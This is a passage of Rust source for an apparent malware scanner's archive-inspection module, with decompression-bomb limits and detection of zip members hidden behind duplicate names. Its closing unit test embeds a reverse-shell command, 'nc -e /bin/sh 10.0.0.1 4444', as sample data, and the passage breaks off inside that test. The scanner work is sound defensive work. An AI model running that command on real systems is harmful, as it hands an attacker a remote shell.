//! What is inside a file: rule matches, and for an archive, its members.
//!
//! Archives are opened in memory and never extracted to disk. Each member is
//! hashed and run through the rules, and an archive inside an archive is
//! opened in turn, down to a fixed depth.
//!
//! Every reader is bounded, because an archive is a file a stranger chose: a
//! zip of a few kilobytes can unpack to petabytes. A member that expands past
//! a ratio of its compressed size is treated as a bomb and left, and there are
//! ceilings on depth, member count, member size and total bytes. Whatever a
//! limit stopped is reported, never skipped in silence.

use std::cell::Cell;
use std::fs::File;
use std::io::{BufRead, BufReader, Cursor, Read, Seek, SeekFrom};
use std::path::Path;
use std::rc::Rc;
use std::sync::Arc;

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use crate::config::Config;
use crate::documents;
use crate::indicators::Indicators;
use crate::rules::{self, RuleHit};
use crate::state::Severity;

const MB: u64 = 1024 * 1024;

/// Which formats this version opens. A change here makes a scan read again what an older version passed over.
pub const READERS: &str = "xz-gz-dup";

/// A member may expand this far beyond its compressed size before it counts
/// as a bomb, so a megabyte of zeros is fine and a gigabyte is not.
const BOMB_FLOOR: u64 = MB;

/// Notes kept per file, so a thousand encrypted members make one list, not a
/// thousand.
const MAX_NOTES: usize = 20;

/// A 7z dictionary is allocated up front, so it is checked before decoding.
const MAX_DICTIONARY: u64 = 64 * MB;

/// The same for a .xz, in KiB, with room for what the decoder keeps beside its dictionary.
const XZ_MEMORY_KB: u32 = (MAX_DICTIONARY / 1024) as u32 + 1024;

/// The ceilings for one file.
#[derive(Debug, Clone)]
pub struct Limits {
    /// Archives inside archives, the outer one counting as one.
    pub depth: u32,
    pub members: u32,
    /// The most of one member held in memory.
    pub member_bytes: u64,
    /// Everything unpacked from one file, at every depth.
    pub total_bytes: u64,
    /// Unpacked size over compressed size.
    pub ratio: u64,
    /// The user's rules, compiled for this scan.
    pub own_rules: Option<Arc<yara_x::Rules>>,
    /// Hashes and names a member is compared against.
    pub indicators: Arc<Indicators>,
    /// Hashes of known malware the user imported.
    pub known: crate::knownhashes::Known,
}

impl Limits {
    /// The limits with the user's rules, indicators and known hashes loaded.
    pub fn loaded(config: &Config) -> Self {
        let mut limits = Self::for_config(config);
        limits.own_rules = crate::indicators::load_rules().rules;
        limits.indicators = Arc::new(Indicators::load());
        limits.known = crate::knownhashes::Known::open();
        limits
    }

    pub fn for_config(config: &Config) -> Self {
        Self {
            depth: 3,
            members: 10_000,
            member_bytes: config.max_file_bytes().min(32 * MB),
            total_bytes: 512 * MB,
            ratio: 200,
            own_rules: None,
            indicators: Arc::default(),
            known: Default::default(),
        }
    }
}

/// Something a limit or a lock kept from being checked.
///
/// `member` is empty when it is the file itself.
#[derive(Serialize, Deserialize, Clone, Debug, PartialEq)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum Unchecked {
    Bomb { member: String, ratio: u64 },
    TooDeep { member: String, depth: u32 },
    TooManyMembers { limit: u32 },
    TooLarge { limit_mb: u64 },
    MemberTooLarge { member: String, limit_mb: u64 },
    Encrypted { member: String },
    Unreadable { member: String, reason: String },
    /// An archive of a kind GRT Sentry has no reader for.
    Unsupported { member: String, format: String },
}

impl Unchecked {
    /// A bomb is a reason for suspicion. The rest only mean the check was
    /// partial.
    pub fn severity(&self) -> Severity {
        match self {
            Unchecked::Bomb { .. } => Severity::Warning,
            _ => Severity::Info,
        }
    }

    pub fn sentence(&self) -> String {
        let name = |member: &str| if member.is_empty() { "The archive".to_string() } else { member.to_string() };
        match self {
            Unchecked::Bomb { member, ratio } => format!(
                "{} unpacks to more than {ratio} times its compressed size, which is how a decompression bomb works. It was not unpacked further.",
                name(member)
            ),
            Unchecked::TooDeep { member, depth } => format!(
                "{} is an archive nested more than {depth} deep and was not opened.",
                name(member)
            ),
            Unchecked::TooManyMembers { limit } => {
                format!("The archive holds more than {limit} files; the rest were not checked.")
            }
            Unchecked::TooLarge { limit_mb } => {
                format!("The archive unpacks to more than {limit_mb} MB; the rest was not checked.")
            }
            Unchecked::MemberTooLarge { member, limit_mb } => {
                format!("{member} is larger than {limit_mb} MB, and only its first {limit_mb} MB were checked.")
            }
            Unchecked::Encrypted { member } => format!(
                "{} is protected by a password and could not be checked. Malware is often sent this way, with the password in the message, so that scanners cannot look inside.",
                name(member)
            ),
            Unchecked::Unreadable { member, reason } => format!("{} could not be read: {reason}.", name(member)),
            Unchecked::Unsupported { member, format } => format!(
                "{} is a {format} archive, which GRT Sentry does not open, so what is inside was not checked. Unpack it and scan the folder to check it.",
                name(member)
            ),
        }
    }
}

/// Everything learned about one file's contents.
#[derive(Serialize, Deserialize, Clone, Debug, Default, PartialEq)]
pub struct ContentReport {
    pub hits: Vec<RuleHit>,
    /// Members looked at, when the file is an archive.
    pub members: u32,
    pub unchecked: Vec<Unchecked>,
    /// The file went away before it was read, so this says nothing about it and must not be kept.
    #[serde(skip)]
    pub gone: bool,
}

impl ContentReport {
    /// The worst thing in the report, if there is anything.
    pub fn severity(&self) -> Option<Severity> {
        self.hits
            .iter()
            .map(|h| h.severity)
            .chain(self.unchecked.iter().map(|u| u.severity()))
            .max()
    }

    /// The title for a file nothing was found in and part of which was not checked.
    pub fn unchecked_title(&self) -> &'static str {
        if self.unchecked.iter().any(|u| matches!(u, Unchecked::Bomb { .. })) {
            BOMB
        } else if self.unchecked.iter().any(|u| matches!(u, Unchecked::Encrypted { .. })) {
            LOCKED
        } else if self.members == 0 && self.unchecked.iter().all(|u| matches!(u, Unchecked::Unsupported { .. })) {
            NOT_OPENED
        } else {
            PARTLY
        }
    }
}

const BOMB: &str = "Possible decompression bomb";
const LOCKED: &str = "Archive protected by a password";
const NOT_OPENED: &str = "Archive not opened";
const PARTLY: &str = "Archive only partly checked";

/// Whether a stored title came from `unchecked_title`.
pub fn is_unchecked_title(title: &str) -> bool {
    [BOMB, LOCKED, NOT_OPENED, PARTLY].contains(&title)
}

/// Runs the rules over a file and, if it is an archive, over its members.
pub fn inspect(path: &Path, limits: &Limits) -> ContentReport {
    let mut walker = Walker { limits, report: ContentReport::default(), total: 0, stopped: false };

    match rules::scan_file(path) {
        Ok(hits) => walker.report.hits = hits,
        Err(e) if e == rules::GONE => return ContentReport { gone: true, ..Default::default() },
        Err(e) => walker.note(Unchecked::Unreadable { member: String::new(), reason: e }),
    }
    if let Some(own) = &limits.own_rules {
        match rules::scan_file_with(own, path) {
            Ok(hits) => walker.report.hits.extend(hits),
            Err(e) if e == rules::GONE => return ContentReport { gone: true, ..Default::default() },
            Err(e) => walker.note(Unchecked::Unreadable { member: String::new(), reason: e }),
        }
    }

    let Ok(mut file) = File::open(path) else {
        walker.report.gone = true;
        return walker.report;
    };
    let length = file.metadata().map(|m| m.len()).unwrap_or(0);
    let mut head = Vec::with_capacity(512);
    if (&mut file).take(512).read_to_end(&mut head).is_err() || file.rewind().is_err() {
        return walker.report;
    }

    match sniff(&head) {
        Some(Kind::Other(_)) if from_distribution(path) => {}
        Some(kind) => walker.open(kind, file, length, "", 1),
        None => {}
    }
    walker.report
}

/// Kernel modules and firmware are twenty thousand Zstandard files of the distribution's, and a note on each would
/// bury the rest.
fn from_distribution(path: &Path) -> bool {
    ["/usr/lib", "/usr/share", "/lib"].iter().any(|root| path.starts_with(root))
}

/// The same as `inspect`, for bytes already in memory, such as a mail attachment.
pub fn inspect_data(data: &[u8], limits: &Limits) -> ContentReport {
    let mut walker = Walker { limits, report: ContentReport::default(), total: 0, stopped: false };
    match rules::scan_bytes(data) {
        Ok(hits) => walker.report.hits = hits,
        Err(e) => walker.note(Unchecked::Unreadable { member: String::new(), reason: e }),
    }
    if let Some(own) = &limits.own_rules {
        match rules::scan_with(own, data) {
            Ok(hits) => walker.report.hits.extend(hits),
            Err(e) => walker.note(Unchecked::Unreadable { member: String::new(), reason: e }),
        }
    }
    if let Some(kind) = sniff(&data[..data.len().min(512)]) {
        walker.open(kind, Cursor::new(data), data.len() as u64, "", 1);
    }
    walker.report
}

#[derive(Debug, Clone, Copy, PartialEq)]
enum Kind {
    Zip,
    Gzip,
    Xz,
    Tar,
    SevenZip,
    /// Named, and not opened.
    Other(&'static str),
    /// Old Office files and the VBA project inside new ones.
    Ole,
    Pdf,
    OneNote,
}

/// What the bytes say a file is, whatever its name says.
fn sniff(head: &[u8]) -> Option<Kind> {
    if head.starts_with(b"PK\x03\x04") || head.starts_with(b"PK\x05\x06") {
        Some(Kind::Zip)
    } else if head.starts_with(&[0x1F, 0x8B]) {
        Some(Kind::Gzip)
    } else if head.starts_with(b"\xFD7zXZ\0") {
        Some(Kind::Xz)
    } else if head.starts_with(b"Rar!\x1A\x07") {
        Some(Kind::Other("RAR"))
    } else if head.starts_with(b"BZh") && head.get(4..10) == Some(b"\x31\x41\x59\x26\x53\x59") {
        Some(Kind::Other("bzip2"))
    } else if head.starts_with(&[0x28, 0xB5, 0x2F, 0xFD]) {
        Some(Kind::Other("Zstandard"))
    } else if head.starts_with(&[0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C]) {
        Some(Kind::SevenZip)
    } else if head.len() >= 262 && &head[257..262] == b"ustar" {
        Some(Kind::Tar)
    } else if head.starts_with(&documents::OLE_MAGIC) {
        Some(Kind::Ole)
    } else if head.starts_with(&documents::ONENOTE_MAGIC) {
        Some(Kind::OneNote)
    } else if head.windows(5).any(|w| w == b"%PDF-") {
        Some(Kind::Pdf)
    } else {
        None
    }
}

fn join(parent: &str, name: &str) -> String {
    if parent.is_empty() {
        name.to_string()
    } else {
        format!("{parent} › {name}")
    }
}

/// A file of a zip that a later one of the same name hides.
struct HiddenMember {
    name: String,
    encrypted: bool,
    compressed: u64,
    header: u64,
}

/// Reads the central directory again for the names that come more than once; the last of each is not listed.
fn hidden_members<R: Read + Seek>(reader: &mut R, directory: u64) -> std::io::Result<Vec<HiddenMember>> {
    reader.seek(SeekFrom::Start(directory))?;
    let mut reader = BufReader::new(reader);
    let mut last = std::collections::HashMap::<Vec<u8>, HiddenMember>::new();
    let mut hidden = Vec::new();
    let mut fixed = [0u8; 46];
    while reader.read_exact(&mut fixed).is_ok() && fixed.starts_with(b"PK\x01\x02") {
        let short = |at: usize| u16::from_le_bytes([fixed[at], fixed[at + 1]]);
        let long = |at: usize| u64::from(u32::from_le_bytes([fixed[at], fixed[at + 1], fixed[at + 2], fixed[at + 3]]));
        let mut name = vec![0; short(28).into()];
        reader.read_exact(&mut name)?;
        reader.seek_relative(i64::from(short(30)) + i64::from(short(32)))?;
        let member = HiddenMember {
            name: String::from_utf8_lossy(&name).into_owned(),
            encrypted: short(8) & 1 != 0,
            compressed: long(20),
            header: long(42),
        };
        hidden.extend(last.insert(name, member));
    }
    Ok(hidden)
}

/// Every member of a gzip file, one after another, as gunzip reads them.
///
/// What follows the last one, padding or anything else that is no gzip, is ignored.
struct GzipMembers<R: Read> {
    current: Option<flate2::bufread::GzDecoder<BufReader<R>>>,
    /// A later member that has given nothing yet, so an error means it is none.
    unproven: bool,
}

impl<R: Read> GzipMembers<R> {
    fn new(reader: R) -> Self {
        Self { current: Some(flate2::bufread::GzDecoder::new(BufReader::new(reader))), unproven: false }
    }
}

impl<R: Read> Read for GzipMembers<R> {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        if buf.is_empty() {
            return Ok(0);
        }
        while let Some(member) = &mut self.current {
            match member.read(buf) {
                Ok(0) => {}
                Err(_) if self.unproven => {
                    self.current = None;
                    break;
                }
                result => {
                    self.unproven = false;
                    return result;
                }
            }
            let Some(mut rest) = self.current.take().map(|m| m.into_inner()) else { break };
            if rest.fill_buf()?.first() == Some(&0x1F) {
                self.unproven = true;
                self.current = Some(flate2::bufread::GzDecoder::new(rest));
            }
        }
        Ok(0)
    }
}

/// Counts what comes out of a decompressor and stops it at a ceiling.
///
/// The counter is shared so that a 7z, which hands out one reader per member,
/// is bounded as a whole.
struct Ceiling<R> {
    inner: R,
    used: Rc<Cell<u64>>,
    limit: u64,
    tripped: Rc<Cell<bool>>,
}

impl<R: Read> Read for Ceiling<R> {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        let read = self.inner.read(buf)?;
        self.used.set(self.used.get() + read as u64);
        if self.used.get() > self.limit {
            self.tripped.set(true);
            return Err(std::io::Error::other("expands past its ratio limit"));
        }
        Ok(read)
    }
}

/// Which ceiling decided how much of a member to read.
#[derive(PartialEq)]
enum Binding {
    Member,
    Total,
    Ratio,
}

struct Walker<'a> {
    limits: &'a Limits,
    report: ContentReport,
    /// Bytes unpacked so far, at every depth.
    total: u64,
    /// Set when a limit for the whole file was reached.
    stopped: bool,
}

impl Walker<'_> {
    fn note(&mut self, unchecked: Unchecked) {
        if self.report.unchecked.len() < MAX_NOTES && !self.report.unchecked.contains(&unchecked) {
            self.report.unchecked.push(unchecked);
        }
    }

    /// The most a whole stream may unpack to, given its compressed size.
    fn stream_ceiling(&self, compressed: u64) -> u64 {
        compressed.max(1).saturating_mul(self.limits.ratio).max(BOMB_FLOOR)
    }

    fn open<R: Read + Seek>(&mut self, kind: Kind, reader: R, compressed: u64, label: &str, depth: u32) {
        match kind {
            Kind::Zip => self.zip(reader, label, depth),
            Kind::Tar => self.tar(reader, label, depth, None),
            Kind::Gzip => self.stream(GzipMembers::new(reader), "(gzip contents)", compressed, label, depth),
            Kind::Xz => {
                let decoder = lzma_rust2::XzReader::new_mem_limit(reader, true, XZ_MEMORY_KB);
                self.stream(decoder, "(xz contents)", compressed, label, depth);
            }
            Kind::Other(format) => {
                self.note(Unchecked::Unsupported { member: label.to_string(), format: format.to_string() })
            }
            Kind::SevenZip => self.seven_zip(reader, compressed, label, depth),
            Kind::Ole | Kind::Pdf | Kind::OneNote => {
                let mut data = Vec::new();
                let cap = self.limits.member_bytes;
                if let Err(e) = reader.take(cap).read_to_end(&mut data) {
                    return self.note(Unchecked::Unreadable { member: label.to_string(), reason: e.to_string() });
                }
                self.document(kind, &data, label, depth);
            }
        }
    }

    /// What a document can run, taken out for the rules.
    fn document(&mut self, kind: Kind, data: &[u8], label: &str, depth: u32) {
        let limit = self.limits.member_bytes.min(self.limits.total_bytes.saturating_sub(self.total)) as usize;
        let cut = match kind {
            Kind::Ole => {
                let Some(ole) = documents::Ole::parse(data) else { return };
                let (macros, cut) = documents::vba_macros(&ole, limit);
                for (module, source) in macros {
                    self.total += source.len() as u64;
                    self.view(join(label, &format!("macro {module}")), source.as_bytes());
                }
                cut
            }
            Kind::Pdf => {
                let parts = documents::pdf_parts(data, limit);
                self.total += parts.view.len() as u64;
                self.view(join(label, "(PDF objects)"), &parts.view);
                for (n, file) in parts.embedded.into_iter().enumerate() {
                    self.total += file.len() as u64;
                    self.member(join(label, &format!("embedded file {}", n + 1)), file, depth);
                }
                parts.cut
            }
            Kind::OneNote => {
                let (files, cut) = documents::onenote_files(data, limit);
                for (n, file) in files.into_iter().enumerate() {
                    self.total += file.len() as u64;
                    self.member(join(label, &format!("embedded file {}", n + 1)), file, depth);
                }
                cut
            }
            _ => false,
        };
        if cut {
            self.note(Unchecked::MemberTooLarge { member: label.to_string(), limit_mb: limit as u64 / MB });
        }
    }

    /// Runs the rules over text taken out of a document. It is not a file, so
    /// it has no hash and opens nothing.
    fn view(&mut self, name: String, data: &[u8]) {
        let mut results = vec![rules::scan_bytes(data)];
        if let Some(own) = &self.limits.own_rules {
            results.push(rules::scan_with(own, data));
        }
        for result in results {
            match result {
                Ok(hits) => {
                    for mut hit in hits {
                        hit.member = Some(name.clone());
                        self.report.hits.push(hit);
                    }
                }
                Err(e) => self.note(Unchecked::Unreadable { member: name.clone(), reason: e }),
            }
        }
    }

    fn zip<R: Read + Seek>(&mut self, reader: R, label: &str, depth: u32) {
        let mut archive = match zip::ZipArchive::new(reader) {
            Ok(archive) => archive,
            Err(e) => return self.note(Unchecked::Unreadable { member: label.to_string(), reason: e.to_string() }),
        };

        for index in 0..archive.len() {
            if self.stopped {
                return;
            }

            let (name, is_dir, encrypted, compressed, declared) = match archive.by_index_raw(index) {
                Ok(entry) => (
                    entry.name().map(|n| n.into_owned()).unwrap_or_else(|_| format!("member {index}")),
                    entry.is_dir(),
                    entry.encrypted(),
                    entry.compressed_size(),
                    entry.size(),
                ),
                Err(e) => {
                    self.note(Unchecked::Unreadable { member: label.to_string(), reason: e.to_string() });
                    return;
                }
            };
            if is_dir {
                continue;
            }

            let full = join(label, &name);
            if encrypted {
                self.note(Unchecked::Encrypted { member: full });
                continue;
            }

            // The header says how far it unpacks. A size that lies low is
            // caught by the ceiling while reading; one that admits to a bomb
            // is believed without unpacking anything.
            if declared > self.stream_ceiling(compressed) {
                let ratio = self.limits.ratio;
                self.note(Unchecked::Bomb { member: full, ratio });
                continue;
            }

            let data = match archive.by_index(index) {
                Ok(mut entry) => self.read_member(&mut entry, Some(compressed), &full),
                Err(e) => {
                    self.note(Unchecked::Unreadable { member: full, reason: e.to_string() });
                    continue;
                }
            };
            if let Some(data) = data {
                self.member(full, data, depth);
            }
        }

        let (directory, shift) = (archive.central_directory_start(), archive.offset());
        self.hidden(archive.into_inner(), directory, shift, label, depth);
    }

    /// The files of a zip that another of the same name follows, which the library leaves out.
    fn hidden<R: Read + Seek>(&mut self, mut reader: R, directory: u64, shift: u64, label: &str, depth: u32) {
        for file in hidden_members(&mut reader, directory).unwrap_or_default() {
            if self.stopped {
                return;
            }
            if file.name.ends_with('/') {
                continue;
            }
            let full = join(label, &file.name);
            if file.encrypted {
                self.note(Unchecked::Encrypted { member: full });
                continue;
            }
            let entry = reader
                .seek(SeekFrom::Start(shift + file.header))
                .ok()
                .and_then(|_| zip::read::read_zipfile_from_stream_with_compressed_size(&mut reader, file.compressed).ok().flatten());
            let Some(mut entry) = entry else {
                let reason = "another file of the same name follows it, and only that one was checked".to_string();
                self.note(Unchecked::Unreadable { member: full, reason });
                continue;
            };
            let data = self.read_member(&mut entry, Some(file.compressed), &full);
            drop(entry);
            if let Some(data) = data {
                self.member(full, data, depth);
            }
        }
    }

    /// A tar, either on its own or inside a compressed stream whose ceiling is
    /// `tripped` when it overflows.
    fn tar<R: Read>(&mut self, reader: R, label: &str, depth: u32, tripped: Option<Rc<Cell<bool>>>) {
        let mut archive = tar::Archive::new(reader);
        let bomb = |walker: &mut Self| {
            let ratio = walker.limits.ratio;
            walker.note(Unchecked::Bomb { member: label.to_string(), ratio });
        };
        let overflowed = |tripped: &Option<Rc<Cell<bool>>>| tripped.as_ref().is_some_and(|t| t.get());

        let entries = match archive.entries() {
            Ok(entries) => entries,
            Err(e) => return self.note(Unchecked::Unreadable { member: label.to_string(), reason: e.to_string() }),
        };

        for entry in entries {
            if self.stopped {
                return;
            }
            let mut entry = match entry {
                Ok(entry) => entry,
                Err(e) => {
                    if overflowed(&tripped) {
                        bomb(self);
                    } else {
                        self.note(Unchecked::Unreadable { member: label.to_string(), reason: e.to_string() });
                    }
                    return;
                }
            };
            // GNU tar unpacks a type it does not know as a plain file, so only what holds no contents is passed over.
            let kind = entry.header().entry_type();
            let empty = kind.is_dir()
                || kind.is_symlink()
                || kind.is_hard_link()
                || kind.is_fifo()
                || kind.is_character_special()
                || kind.is_block_special()
                || kind.is_pax_global_extensions();
            if empty {
                continue;
            }

            let name = entry.path().map(|p| p.to_string_lossy().into_owned()).unwrap_or_else(|_| "member".into());
            let full = join(label, &name);
            let data = self.read_member(&mut entry, None, &full);
            if overflowed(&tripped) {
                bomb(self);
                return;
            }
            if let Some(data) = data {
                self.member(full, data, depth);
            }
        }
    }

    /// One compressed stream, gzip or xz: a tar inside it is walked, anything else is one member.
    fn stream<R: Read>(&mut self, decoder: R, contents: &str, compressed: u64, label: &str, depth: u32) {
        let tripped = Rc::new(Cell::new(false));
        let mut stream = Ceiling {
            inner: decoder,
            used: Rc::new(Cell::new(0)),
            limit: self.stream_ceiling(compressed),
            tripped: tripped.clone(),
        };

        // A .tar.gz or .tar.xz is streamed as a tar, so a large one is never held whole.
        let mut head = Vec::with_capacity(512);
        if let Err(e) = (&mut stream).take(512).read_to_end(&mut head) {
            return self.note(Unchecked::Unreadable { member: label.to_string(), reason: e.to_string() });
        }
        let is_tar = sniff(&head) == Some(Kind::Tar);
        let mut chained = Cursor::new(head).chain(stream);

        if is_tar {
            return self.tar(chained, label, depth, Some(tripped));
        }

        let full = join(label, contents);
        let data = self.read_member(&mut chained, None, &full);
        // Past the member limit, the rest is unpacked and thrown away, which
        // is the only way to tell a large file from a bomb.
        self.drain(&mut chained);
        if tripped.get() {
            // One sentence is enough: the ceiling that stopped the read is the bomb.
            self.report.unchecked.retain(|u| !matches!(u, Unchecked::Unreadable { member, .. } if *member == full));
            let ratio = self.limits.ratio;
            return self.note(Unchecked::Bomb { member: label.to_string(), ratio });
        }
        if let Some(data) = data {
            self.member(full, data, depth);
        }
    }

    fn seven_zip<R: Read + Seek>(&mut self, reader: R, compressed: u64, label: &str, depth: u32) {
        let mut archive = match sevenz_rust2::ArchiveReader::new(reader, sevenz_rust2::Password::empty()) {
            Ok(archive) => archive,
            Err(sevenz_rust2::Error::PasswordRequired) | Err(sevenz_rust2::Error::MaybeBadPassword(_)) => {
                return self.note(Unchecked::Encrypted { member: label.to_string() })
            }
            Err(e) => return self.note(Unchecked::Unreadable { member: label.to_string(), reason: e.to_string() }),
        };

        if let Some(size) = largest_dictionary(archive.archive()) {
            if size > MAX_DICTIONARY {
                return self.note(Unchecked::Unreadable {
                    member: label.to_string(),
                    reason: format!("it asks for {} MB of memory to unpack", size / MB),
                });
            }
        }

        let used = Rc::new(Cell::new(0));
        let tripped = Rc::new(Cell::new(false));
        let limit = self.stream_ceiling(compressed);
        let mut found: Vec<(String, Vec<u8>)> = Vec::new();

        let result = archive.for_each_entries(|entry, reader| {
            if self.stopped {
                return Ok(false);
            }
            if entry.is_directory() || !entry.has_stream() {
                return Ok(true);
            }
            let full = join(label, entry.name());
            let mut bounded = Ceiling { inner: reader, used: used.clone(), limit, tripped: tripped.clone() };
            let data = self.read_member(&mut bounded, None, &full);
            if tripped.get() {
                return Ok(false);
            }
            if let Some(data) = data {
                found.push((full, data));
            }
            // A solid archive decodes in order, so every member is read
            // through even when it is not kept.
            self.drain(&mut bounded);
            Ok(!tripped.get() && !self.stopped)
        });

        if tripped.get() {
            let ratio = self.limits.ratio;
            self.note(Unchecked::Bomb { member: label.to_string(), ratio });
        } else if let Err(e) = result {
            let reason = e.to_string();
            if reason.to_ascii_lowercase().contains("password") {
                self.note(Unchecked::Encrypted { member: label.to_string() });
            } else {
                self.note(Unchecked::Unreadable { member: label.to_string(), reason });
            }
        }

        for (name, data) in found {
            self.member(name, data, depth);
        }
    }

    /// Reads one member up to whichever ceiling is lowest, and says which one
    /// stopped it.
    fn read_member(&mut self, reader: &mut dyn Read, compressed: Option<u64>, name: &str) -> Option<Vec<u8>> {
        if self.report.members >= self.limits.members {
            let limit = self.limits.members;
            self.note(Unchecked::TooManyMembers { limit });
            self.stopped = true;
            return None;
        }
        self.report.members += 1;

        let mut cap = self.limits.member_bytes;
        let mut binding = Binding::Member;
        let remaining = self.limits.total_bytes.saturating_sub(self.total);
        if remaining < cap {
            cap = remaining;
            binding = Binding::Total;
        }
        if let Some(compressed) = compressed {
            let by_ratio = self.stream_ceiling(compressed);
            if by_ratio < cap {
                cap = by_ratio;
                binding = Binding::Ratio;
            }
        }

        let mut data = Vec::new();
        if let Err(e) = reader.take(cap + 1).read_to_end(&mut data) {
            self.note(Unchecked::Unreadable { member: name.to_string(), reason: e.to_string() });
            return None;
        }

        if data.len() as u64 > cap {
            data.truncate(cap as usize);
            self.total += cap;
            match binding {
                Binding::Ratio => {
                    let ratio = self.limits.ratio;
                    self.note(Unchecked::Bomb { member: name.to_string(), ratio });
                    return None;
                }
                Binding::Total => {
                    let limit_mb = self.limits.total_bytes / MB;
                    self.note(Unchecked::TooLarge { limit_mb });
                    self.stopped = true;
                }
                Binding::Member => {
                    let limit_mb = self.limits.member_bytes / MB;
                    self.note(Unchecked::MemberTooLarge { member: name.to_string(), limit_mb });
                }
            }
        } else {
            self.total += data.len() as u64;
        }
        Some(data)
    }

    /// Unpacks the rest of a stream without keeping it, counting it against
    /// the total.
    fn drain(&mut self, reader: &mut dyn Read) {
        let remaining = self.limits.total_bytes.saturating_sub(self.total);
        match std::io::copy(&mut reader.take(remaining + 1), &mut std::io::sink()) {
            Ok(copied) if copied > remaining => {
                self.total = self.limits.total_bytes;
                let limit_mb = self.limits.total_bytes / MB;
                self.note(Unchecked::TooLarge { limit_mb });
                self.stopped = true;
            }
            Ok(copied) => self.total += copied,
            // A ceiling that tripped says so through its own flag.
            Err(_) => {}
        }
    }

    /// Hashes a member, runs the rules over it and opens it if it is itself
    /// an archive.
    fn member(&mut self, name: String, data: Vec<u8>, depth: u32) {
        let sha256 = format!("{:x}", Sha256::digest(&data));

        let mut results = vec![rules::scan_bytes(&data)];
        if let Some(own) = &self.limits.own_rules {
            results.push(rules::scan_with(own, &data));
        }
        if let Some(note) = self.limits.indicators.match_file(&name, &sha256) {
            results.push(Ok(vec![crate::rules::indicator_hit(&note)]));
        }
        if let Some(list) = self.limits.known.lookup(&sha256) {
            results.push(Ok(vec![crate::knownhashes::hit(&list)]));
        }
        for result in results {
            match result {
                Ok(hits) => {
                    for mut hit in hits {
                        hit.member = Some(name.clone());
                        hit.member_sha256 = Some(sha256.clone());
                        self.report.hits.push(hit);
                    }
                }
                Err(e) => self.note(Unchecked::Unreadable { member: name.clone(), reason: e }),
            }
        }

        if let Some(kind) = sniff(&data) {
            if depth >= self.limits.depth {
                let limit = self.limits.depth;
                self.note(Unchecked::TooDeep { member: name, depth: limit });
                return;
            }
            let length = data.len() as u64;
            self.open(kind, Cursor::new(data), length, &name, depth + 1);
        }
    }
}

/// The largest LZMA or LZMA2 dictionary any block of a 7z asks for.
fn largest_dictionary(archive: &sevenz_rust2::Archive) -> Option<u64> {
    archive
        .blocks
        .iter()
        .flat_map(|block| block.coders.iter())
        .filter_map(|coder| {
            let props = coder.properties();
            match coder.encoder_method_id() {
                id if id == sevenz_rust2::EncoderMethod::ID_LZMA && props.len() >= 5 => {
                    Some(u32::from_le_bytes([props[1], props[2], props[3], props[4]]) as u64)
                }
                id if id == sevenz_rust2::EncoderMethod::ID_LZMA2 && !props.is_empty() => {
                    let bits = props[0] as u64 & 0x3F;
                    Some(if bits >= 40 { u32::MAX as u64 } else { (2 | (bits & 1)) << (bits / 2 + 11) })
                }
                _ => None,
            }
        })
        .max()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rules::samples;
    use std::io::Write;

    /// Bytes that do not compress, from a xorshift generator.
    fn noise(length: u64) -> Vec<u8> {
        let mut state: u64 = 0x9E37_79B9_7F4A_7C15;
        (0..length)
            .map(|_| {
                state ^= state << 13;
                state ^= state >> 7;
                state ^= state << 17;
                state as u8
            })
            .collect()
    }

    fn limits() -> Limits {
        Limits {
            depth: 3,
            members: 10_000,
            member_bytes: 32 * MB,
            total_bytes: 512 * MB,
            ratio: 200,
            own_rules: None,
            indicators: Arc::default(),
            known: Default::default(),
        }
    }

    fn zip_of(members: &[(&str, &[u8])]) -> Vec<u8> {
        let mut out = Cursor::new(Vec::new());
        {
            let mut writer = zip::ZipWriter::new(&mut out);
            let options = zip::write::SimpleFileOptions::default()
                .compression_method(zip::CompressionMethod::Deflated);
            for (name, data) in members {
                writer.start_file(*name, options).unwrap();
                writer.write_all(data).unwrap();
            }
            writer.finish().unwrap();
        }
        out.into_inner()
    }

    fn gzip_of(data: &[u8]) -> Vec<u8> {
        let mut encoder = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        encoder.write_all(data).unwrap();
        encoder.finish().unwrap()
    }

    fn xz_of(data: &[u8]) -> Vec<u8> {
        let mut encoder = lzma_rust2::XzWriter::new(Vec::new(), lzma_rust2::XzOptions::default()).unwrap();
        encoder.write_all(data).unwrap();
        encoder.finish().unwrap()
    }

    fn tar_of(members: &[(&str, &[u8])]) -> Vec<u8> {
        let mut builder = tar::Builder::new(Vec::new());
        for (name, data) in members {
            let mut header = tar::Header::new_gnu();
            header.set_size(data.len() as u64);
            header.set_mode(0o644);
            header.set_cksum();
            builder.append_data(&mut header, name, *data).unwrap();
        }
        builder.into_inner().unwrap()
    }

    fn plain_zip(members: &[(&str, &[u8])]) -> Vec<u8> {
        let (mut out, mut directory) = (Vec::new(), Vec::new());
        for (name, data) in members {
            let mut crc = flate2::Crc::new();
            crc.update(data);
            let mut shared = vec![20, 0, 0, 0, 0, 0, 0, 0, 0, 0];
            shared.extend(crc.sum().to_le_bytes());
            shared.extend((data.len() as u32).to_le_bytes());
            shared.extend((data.len() as u32).to_le_bytes());
            shared.extend((name.len() as u16).to_le_bytes());
            shared.extend([0, 0]);
            directory.extend(b"PK\x01\x02\x14\0");
            directory.extend(&shared);
            directory.extend([0; 10]);
            directory.extend((out.len() as u32).to_le_bytes());
            directory.extend(name.as_bytes());
            out.extend(b"PK\x03\x04");
            out.extend(&shared);
            out.extend(name.as_bytes());
            out.extend(*data);
        }
        let start = out.len() as u32;
        out.extend(&directory);
        out.extend(b"PK\x05\x06\0\0\0\0");
        out.extend([(members.len() as u16).to_le_bytes(), (members.len() as u16).to_le_bytes()].concat());
        out.extend((directory.len() as u32).to_le_bytes());
        out.extend(start.to_le_bytes());
        out.extend([0, 0]);
        out
    }

    #[test]
    fn a_file_hidden_behind_another_of_the_same_name_is_read() {
        let shell: &[u8] = b"nc -e /bin/sh 10.0.0.1 4444";
        for members in [[("a.sh", shell), ("a.sh", b"harmless")], [("a.sh", b"harmless"), ("a.sh", shell)]] {
            let plain = plain_zip(&members);
            for data in [plain.clone(), [b"#!/bin/sh\nexit\n".as_slice(), &plain].concat()] {
                let mut walker = Walker { limits: &limits(), report: ContentReport::default(), total: 0, stopped: false };
